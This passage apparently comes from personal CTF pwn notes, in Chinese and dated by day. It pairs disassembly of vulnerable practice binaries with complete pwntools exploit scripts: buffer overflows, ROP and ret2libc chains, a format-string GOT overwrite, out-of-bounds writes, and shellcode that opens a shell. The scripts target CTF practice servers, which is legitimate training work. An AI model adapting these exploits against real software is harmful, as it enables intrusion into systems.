# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
leave = rop.find_gadget(['leave','ret'])[0]
# print(leave)

# rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
# info("rdi addr : {:#x}".format(rdi))

payload1 = b"A"*0x28
s(payload1)
rl(b'A'*0x28)
ebp = u32(p.recv(4))
success("fake_ebp: {:#x}".format(ebp-0x30))
success("bin_sh: {:#x}".format(ebp-0x38))

payload2 = b'bbbb' + p32(elf.sym['system']) + b'AAAA' + p32(ebp-0x28) + b'/bin/sh\x00'
payload2 = payload2.ljust(0x28,b'\x00') + p32(ebp-0x38) + p32(leave)
# debug()
sl(payload2)
# pause()
inter()
```

## 11.14

### [FSCTF 2023]rdi

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  _BYTE buf[128]; // [rsp+10h] [rbp-80h] BYREF

  init(argc, argv, envp);
  info();
  read(0, buf, 0xA0uLL);
  return 0;
}
int __fastcall gift(const char *a1)
{
  return system(a1);
}
```

使用sh也可以

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "xxx"
    port = 1111
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))

rsi_r15 = rop.find_gadget(['pop rsi'])[0]

bin_sh = 0x000000000601088

offset = 0x80 + 8
payload = b'A'*0x88+ p64(rdi) + p64(next(elf.search("sh"))) + p64(0x0000000004006FB)
print(hex(len(payload)))
sl(payload)
# puts = get_addr()
# success("puts: {:#x}".format(puts))
inter()
```

### [SWPUCTF 2022 新生赛]FindanotherWay

很简单不知道为什么没人做

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node5.anna.nssctf.cn"
    port = 28134
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))
offset = 0xC + 8
payload = cyclic(offset) + p64(0x401250)
sl(payload)
inter()
```

### [watevrCTF 2019]Voting Machine 2

​

![image](./images/10.webp)

​

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='i386')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node5.anna.nssctf.cn"
    port = 24551
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
# rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
# info("rdi addr : {:#x}".format(rdi))
payload = 2 * b'a' + fmtstr_payload(8,{elf.got['puts']:elf.sym['super_secret_function']},numbwritten=2)
s(payload)
pr()

sl(b'cat flag')
p.recvuntil('lag')
flag = p.recv(44)
print(flag)
inter()
```

### [HGAME 2023 week1]choose_the_seat

```c
void __noreturn vuln()
{
  int v0; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v1; // [rsp+8h] [rbp-8h]

  v1 = __readfsqword(0x28u);
  puts("Here is the seat from 0 to 9, please choose one.");
  __isoc99_scanf("%d", &v0);
  if ( v0 > 9 )
  {
    printf("There is no such seat");
    exit(1);
  }
  puts("please input your name");
  read(0, &seats[16 * v0], 0x10uLL);
  printf("Your name is ");
  puts(&seats[16 * v0]);
  printf("Your seat is %d\n", v0);
  printf("Bye");
  exit(0);
}
```

数组越界

​

![image](./images/11.webp)

​

修改exit为_start循环

然后后一位为read

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node5.anna.nssctf.cn"
    port = 29296
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
libc = ELF('./libc-2.31.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))
sl("-6")
sa(b'name',p64(elf.symbols['main']))
sla(b'one.\n',b'-7')
p.sendafter(b'name',b'\xc0')
p.recvuntil(b'Your name is ')
libc_base=u64(p.recv(6)+b'\x00\x00')-libc.symbols['read']
print('libc_base:'+hex(libc_base))
system_addr=libc_base+libc.symbols['system']
p.sendlineafter(b'one.\n',b'-9')
p.sendafter(b'name',b'/bin/sh\x00'+p64(system_addr))
p.interactive()
```

## 11.15

### [SWPUCTF 2023 秋季新生赛]Shellcode

​

![image](./images/12.webp)

​

开启了PIE和Canary和RELRO

```x86asm
.text:00000000000011AD                 push    rbp
.text:00000000000011AE                 mov     rbp, rsp
.text:00000000000011B1                 sub     rsp, 70h
.text:00000000000011B5                 mov     rax, fs:28h
.text:00000000000011BE                 mov     [rbp+var_8], rax
.text:00000000000011C2                 xor     eax, eax
.text:00000000000011C4                 mov     rax, cs:stdout@@GLIBC_2_2_5
.text:00000000000011CB                 mov     esi, 0          ; buf
.text:00000000000011D0                 mov     rdi, rax        ; stream
.text:00000000000011D3                 call    _setbuf
.text:00000000000011D8                 mov     rax, cs:stderr@@GLIBC_2_2_5
.text:00000000000011DF                 mov     esi, 0          ; buf
.text:00000000000011E4                 mov     rdi, rax        ; stream
.text:00000000000011E7                 call    _setbuf
.text:00000000000011EC                 mov     rax, cs:stdin@@GLIBC_2_2_5
.text:00000000000011F3                 mov     esi, 0          ; buf
.text:00000000000011F8                 mov     rdi, rax        ; stream
.text:00000000000011FB                 call    _setbuf
.text:0000000000001200                 lea     rdi, s          ; "Hello! Welcome to the pwn world!"
.text:0000000000001207                 call    _puts
.text:000000000000120C                 lea     rdi, aDoYouKnowWhatS ; "Do you know what shellcode is?"
.text:0000000000001213                 call    _puts
.text:0000000000001218                 lea     rdi, aLetSHaveATry ; "Let's have a try!"
.text:000000000000121F                 call    _puts
.text:0000000000001224                 lea     rax, [rbp+buf]
.text:0000000000001228                 mov     edx, 64h ; 'd'  ; nbytes
.text:000000000000122D                 mov     rsi, rax        ; buf
.text:0000000000001230                 mov     edi, 0          ; fd
.text:0000000000001235                 call    _read
.text:000000000000123A                 lea     rax, [rbp+buf]
.text:000000000000123E                 call    rax
.text:0000000000001240                 mov     eax, 0
.text:0000000000001245                 mov     rcx, [rbp+var_8]
.text:0000000000001249                 xor     rcx, fs:28h
.text:0000000000001252                 jz      short locret_1259
.text:0000000000001254                 call    ___stack_chk_fail
```

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "xxx"
    port = 1111
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))
sl(asm(shellcraft.sh()))
inter()
```

## 11.16

### [NSSRound#9 Basic]MyExec

```x86asm
.text:0000000000001325                 push    rbp
.text:0000000000001326                 mov     rbp, rsp
.text:0000000000001329                 sub     rsp, 10h
.text:000000000000132D ; 3:   init(argc, argv, envp);
.text:000000000000132D                 mov     eax, 0
.text:0000000000001332                 call    init
.text:0000000000001337 ; 4:   sandbox();
.text:0000000000001337                 mov     eax, 0
.text:000000000000133C                 call    sandbox
.text:0000000000001341 ; 5:   puts("test NSS sandbox");
.text:0000000000001341                 lea     rax, s          ; "test NSS sandbox"
.text:0000000000001348                 mov     rdi, rax        ; s
.text:000000000000134B                 call    _puts
.text:0000000000001350 ; 6:   mmap((void *)0x50000, 0x1000uLL, 7, 50, -1, 0LL);
.text:0000000000001350                 mov     r9d, 0          ; offset
.text:0000000000001356                 mov     r8d, 0FFFFFFFFh ; fd
.text:000000000000135C                 mov     ecx, 32h ; '2'  ; flags
.text:0000000000001361                 mov     edx, 7          ; prot
.text:0000000000001366                 mov     esi, 1000h      ; len
.text:000000000000136B                 mov     edi, 50000h     ; addr
.text:0000000000001370                 mov     eax, 0
.text:0000000000001375                 call    _mmap
.text:000000000000137A ; 7:   read(0, (void *)0x50000, 0x64uLL);
.text:000000000000137A                 cdqe
.text:000000000000137C                 mov     [rbp+var_8], rax
.text:0000000000001380                 mov     edx, 64h ; 'd'  ; nbytes
.text:0000000000001385                 mov     esi, 50000h     ; buf
.text:000000000000138A                 mov     edi, 0          ; fd
.text:000000000000138F                 call    _read
.text:0000000000001394 ; 8:   MEMORY[0x50000]();
.text:0000000000001394                 mov     eax, 0
.text:0000000000001399                 mov     edx, 50000h
.text:000000000000139E                 call    rdx
.text:00000000000013A0 ; 9:   return 0;
.text:00000000000013A0                 mov     eax, 0
.text:00000000000013A5                 leave
.text:00000000000013A6                 retn
```

ret2shellcode

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node5.anna.nssctf.cn"
    port = 21775
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
# rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
# info("rdi addr : {:#x}".format(rdi))
shellcode = asm(shellcraft.sh())
sl(shellcode)
inter()
```

### [MoeCTF 2022]ret2libc

```x86asm
.text:0000000000401183 buf             = byte ptr -40h
.text:0000000000401183
.text:0000000000401183 ; __unwind {
.text:0000000000401183                 endbr64
.text:0000000000401187                 push    rbp
.text:0000000000401188                 mov     rbp, rsp
.text:000000000040118B                 sub     rsp, 40h
.text:000000000040118F                 lea     rax, [rbp+buf]
.text:0000000000401193                 mov     edx, 70h ; 'p'  ; nbytes
.text:0000000000401198                 mov     rsi, rax        ; buf
.text:000000000040119B                 mov     edi, 0          ; fd
.text:00000000004011A0                 call    _read
.text:00000000004011A5                 nop
.text:00000000004011A6                 leave
.text:00000000004011A7                 retn
```

libc6_2.35-0ubuntu3.2_amd64

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node5.anna.nssctf.cn"
    port = 22681
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))
offset = 0x40 + 8

payload1 = flat([cyclic(offset),rdi,elf.got['puts'],elf.plt['puts'],0x000000000401187])
sl(payload1)
puts_addr = get_addr()
success("puts: {:#x}".format(puts_addr))
libc_base = puts_addr - 0x80ed0
system = 0x50d60 + libc_base
str_bin_sh = 0x1d8698 + libc_base
payload2 = flat([cyclic(offset),ret,rdi,str_bin_sh,system])
sl(payload2)
# debug()
inter()
```

### [MoeCTF 2021]ezROP

```x86asm
.text:00000000004009A0                 push    rbp
.text:00000000004009A1                 mov     rbp, rsp
.text:00000000004009A4                 push    rbx
.text:00000000004009A5                 sub     rsp, 48h
.text:00000000004009A9 ; 7:   memset(s, 0, sizeof(s));
.text:00000000004009A9                 lea     rdx, [rbp+s]
.text:00000000004009AD                 mov     eax, 0
.text:00000000004009B2                 mov     ecx, 6
.text:00000000004009B7                 mov     rdi, rdx
.text:00000000004009BA                 rep stosq
.text:00000000004009BD ; 8:   v3 = 0;
.text:00000000004009BD                 mov     rdx, rdi
.text:00000000004009C0                 mov     [rdx], ax
.text:00000000004009C3 ; 9:   puts("Input your Plaintext to be encrypted");
.text:00000000004009C3                 add     rdx, 2
.text:00000000004009C7                 mov     edi, offset aInputYourPlain ; "Input your Plaintext to be encrypted"
.text:00000000004009CC                 call    _puts
.text:00000000004009D1 ; 10:   gets(s);
.text:00000000004009D1                 lea     rax, [rbp+s]
.text:00000000004009D5                 mov     rdi, rax
.text:00000000004009D8                 mov     eax, 0
.text:00000000004009DD                 call    _gets
.text:00000000004009E2                 jmp     loc_400AB4
.text:00000000004009E7 ; ---------------------------------------------------------------------------
.text:00000000004009E7 ; 16:     if ( s[x] <= 96 || s[x] > 122 )
.text:00000000004009E7
.text:00000000004009E7 loc_4009E7:                             ; CODE XREF: encrypt+12B↓j
.text:00000000004009E7                 mov     eax, cs:x
.text:00000000004009ED                 mov     eax, eax
.text:00000000004009EF                 movzx   eax, [rbp+rax+s]
.text:00000000004009F4                 cmp     al, 60h ; '`'
.text:00000000004009F6                 jle     short loc_400A27
.text:00000000004009F8                 mov     eax, cs:x
.text:00000000004009FE                 mov     eax, eax
.text:0000000000400A00                 movzx   eax, [rbp+rax+s]
.text:0000000000400A05                 cmp     al, 7Ah ; 'z'
.text:0000000000400A07                 jg      short loc_400A27
.text:0000000000400A09 ; 30:       s[x] ^= 0xEu;
.text:0000000000400A09                 mov     eax, cs:x
.text:0000000000400A0F                 mov     edx, cs:x
.text:0000000000400A15                 mov     edx, edx
.text:0000000000400A17                 movzx   edx, [rbp+rdx+s]
.text:0000000000400A1C                 xor     edx, 0Eh
.text:0000000000400A1F                 mov     eax, eax
.text:0000000000400A21                 mov     [rbp+rax+s], dl
.text:0000000000400A25                 jmp     short loc_400AA5
.text:0000000000400A27 ; ---------------------------------------------------------------------------
.text:0000000000400A27 ; 18:       if ( s[x] <= 64 || s[x] > 90 )
.text:0000000000400A27
.text:0000000000400A27 loc_400A27:                             ; CODE XREF: encrypt+56↑j
.text:0000000000400A27                                         ; encrypt+67↑j
.text:0000000000400A27                 mov     eax, cs:x
.text:0000000000400A2D                 mov     eax, eax
.text:0000000000400A2F                 movzx   eax, [rbp+rax+s]
.text:0000000000400A34                 cmp     al, 40h ; '@'
.text:0000000000400A36                 jle     short loc_400A67
.text:0000000000400A38                 mov     eax, cs:x
.text:0000000000400A3E                 mov     eax, eax
.text:0000000000400A40                 movzx   eax, [rbp+rax+s]
.text:0000000000400A45                 cmp     al, 5Ah ; 'Z'
.text:0000000000400A47                 jg      short loc_400A67
.text:0000000000400A49 ; 25:         s[x] ^= 0xDu;
.text:0000000000400A49                 mov     eax, cs:x
.text:0000000000400A4F                 mov     edx, cs:x
.text:0000000000400A55                 mov     edx, edx
.text:0000000000400A57                 movzx   edx, [rbp+rdx+s]
.text:0000000000400A5C                 xor     edx, 0Dh
.text:0000000000400A5F                 mov     eax, eax
.text:0000000000400A61                 mov     [rbp+rax+s], dl
.text:0000000000400A65                 jmp     short loc_400AA5
.text:0000000000400A67 ; ---------------------------------------------------------------------------
.text:0000000000400A67 ; 20:         if ( s[x] > 47 && s[x] <= 57 )
.text:0000000000400A67
.text:0000000000400A67 loc_400A67:                             ; CODE XREF: encrypt+96↑j
.text:0000000000400A67                                         ; encrypt+A7↑j
.text:0000000000400A67                 mov     eax, cs:x
.text:0000000000400A6D                 mov     eax, eax
.text:0000000000400A6F                 movzx   eax, [rbp+rax+s]
.text:0000000000400A74                 cmp     al, 2Fh ; '/'
.text:0000000000400A76                 jle     short loc_400AA5
.text:0000000000400A78                 mov     eax, cs:x
.text:0000000000400A7E                 mov     eax, eax
.text:0000000000400A80                 movzx   eax, [rbp+rax+s]
.text:0000000000400A85                 cmp     al, 39h ; '9'
.text:0000000000400A87                 jg      short loc_400AA5
.text:0000000000400A89 ; 21:           s[x] ^= 0xCu;
.text:0000000000400A89                 mov     eax, cs:x
.text:0000000000400A8F                 mov     edx, cs:x
.text:0000000000400A95                 mov     edx, edx
.text:0000000000400A97                 movzx   edx, [rbp+rdx+s]
.text:0000000000400A9C                 xor     edx, 0Ch
.text:0000000000400A9F                 mov     eax, eax
.text:0000000000400AA1                 mov     [rbp+rax+s], dl
.text:0000000000400AA5 ; 32:     ++x;
.text:0000000000400AA5
.text:0000000000400AA5 loc_400AA5:                             ; CODE XREF: encrypt+85↑j
.text:0000000000400AA5                                         ; encrypt+C5↑j ...
.text:0000000000400AA5                 mov     eax, cs:x
.text:0000000000400AAB                 add     eax, 1
.text:0000000000400AAE                 mov     cs:x, eax
.text:0000000000400AB4 ; 13:     v0 = (unsigned int)x;
.text:0000000000400AB4
.text:0000000000400AB4 loc_400AB4:                             ; CODE XREF: encrypt+42↑j
.text:0000000000400AB4                 mov     eax, cs:x
.text:0000000000400ABA ; 11:   while ( 1 )
.text:0000000000400ABA                 mov     ebx, eax
.text:0000000000400ABC ; 14:     if ( v0 >= strlen(s) )
.text:0000000000400ABC                 lea     rax, [rbp+s]
.text:0000000000400AC0                 mov     rdi, rax        ; s
.text:0000000000400AC3                 call    _strlen
.text:0000000000400AC8 ; 15:       break;
.text:0000000000400AC8                 cmp     rbx, rax
.text:0000000000400ACB                 jb      loc_4009E7
.text:0000000000400AD1 ; 34:   puts("Ciphertext");
.text:0000000000400AD1                 mov     edi, offset aCiphertext ; "Ciphertext"
.text:0000000000400AD6                 call    _puts
.text:0000000000400ADB ; 35:   return puts(s);
.text:0000000000400ADB                 lea     rax, [rbp+s]
.text:0000000000400ADF                 mov     rdi, rax        ; s
.text:0000000000400AE2                 call    _puts
.text:0000000000400AE7                 nop
.text:0000000000400AE8                 add     rsp, 48h
.text:0000000000400AEC                 pop     rbx
.text:0000000000400AED                 pop     rbp
.text:0000000000400AEE                 retn
```

libc6_2.23-0ubuntu11.3_amd64

```python
from struct import pack
from ctypes import *
from pwn import *
from LibcSearcher import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node5.anna.nssctf.cn"
    port = 22814
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))
sl("1")
offset = 0x50 + 8

payload1 = flat([cyclic(offset),rdi,elf.got['puts'],elf.plt['puts'],0x4009A0])
sl(payload1)
rl('Ciphertext\n')
rl('\n')
puts = u64(p.recv(6).ljust(8,b'\x00'))
success("put: {:#x}".format(puts))

payload1 = flat([cyclic(offset),rdi,elf.got['gets'],elf.plt['puts'],0x4009A0])
sl(payload1)
rl('Ciphertext\n')
rl('\n')
gets = u64(p.recv(6).ljust(8,b'\x00'))
success("gets: {:#x}".format(gets))

# libc = LibcSearcher('puts',puts)

libc_base = puts - 0x6f6a0
system = 0x453a0 + libc_base
str_bin_sh = 0x18ce57 + libc_base
payload2 = flat([cyclic(offset),ret,rdi,str_bin_sh,system])
sl(payload2)
inter()
```
